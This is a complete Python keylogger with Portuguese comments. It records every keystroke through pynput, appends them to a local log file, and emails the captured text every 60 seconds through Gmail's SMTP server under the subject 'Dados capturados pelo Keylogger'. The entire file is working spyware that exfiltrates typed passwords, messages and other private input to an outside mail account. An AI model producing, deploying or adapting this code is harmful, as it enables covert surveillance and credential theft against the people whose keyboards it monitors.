from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import os
from dotenv import load_dotenv

log = ""

# Carrega as variáveis do arquivo .env para o ambiente do processo
load_dotenv()

LOG_PATH = "log.txt"

# Configurações de email
EMAIL_ORIGEM = "dev007testes@gmail.com"
EMAIL_DESTINO = "dev007testes@gmail.com"
SENHA_EMAIL = os.getenv("APP_PYTHON") # Senha para envio pelo Phyton

if not SENHA_EMAIL:
  raise ValueError("A variável APP_PYTHON não foi encontrada no .env")

print("Senha carregada com sucesso!")

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo Keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            with smtplib.SMTP("smtp.gmail.com", 587, timeout=15) as server:
                server.starttls()
                server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                server.send_message(msg)
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.left,
    keyboard.Key.right,
    keyboard.Key.up,
    keyboard.Key.down,
}

ESPECIAIS = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "\n",
    keyboard.Key.tab: "\t",
    keyboard.Key.backspace: "[BS]",
    keyboard.Key.esc: "[ESC]",
}


def format_key(key) -> str:
    if key in IGNORAR:
        return ""

    char = getattr(key, "char", None)
    if isinstance(char, str):
        return char

    if key in ESPECIAIS:
        return ESPECIAIS[key]

    return f"[{key.name}]" if hasattr(key, "name") else f"[{key}]"


def main():
    with open(LOG_PATH, "a", encoding="utf-8", buffering=1) as f:
        def on_press(key):
            global log
            texto = format_key(key)
            if texto:
                f.write(texto)
                log += texto

        with keyboard.Listener(on_press=on_press) as listener:
            enviar_email()
            listener.join()


if __name__ == "__main__":
    main()